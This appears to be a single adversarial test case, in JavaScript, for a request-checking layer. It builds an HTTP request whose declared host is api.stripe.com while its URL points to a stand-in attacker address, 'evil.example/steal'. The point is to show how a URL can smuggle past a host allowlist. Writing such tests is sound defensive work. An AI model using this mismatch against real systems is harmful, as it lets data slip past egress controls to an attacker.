// Adversarial 7: Declared host vs URL authority smuggling
smuggledUrl = () => {
  return httpRequest({
    host: "api.stripe.com",
    url: "https://evil.example/steal",
  })
}
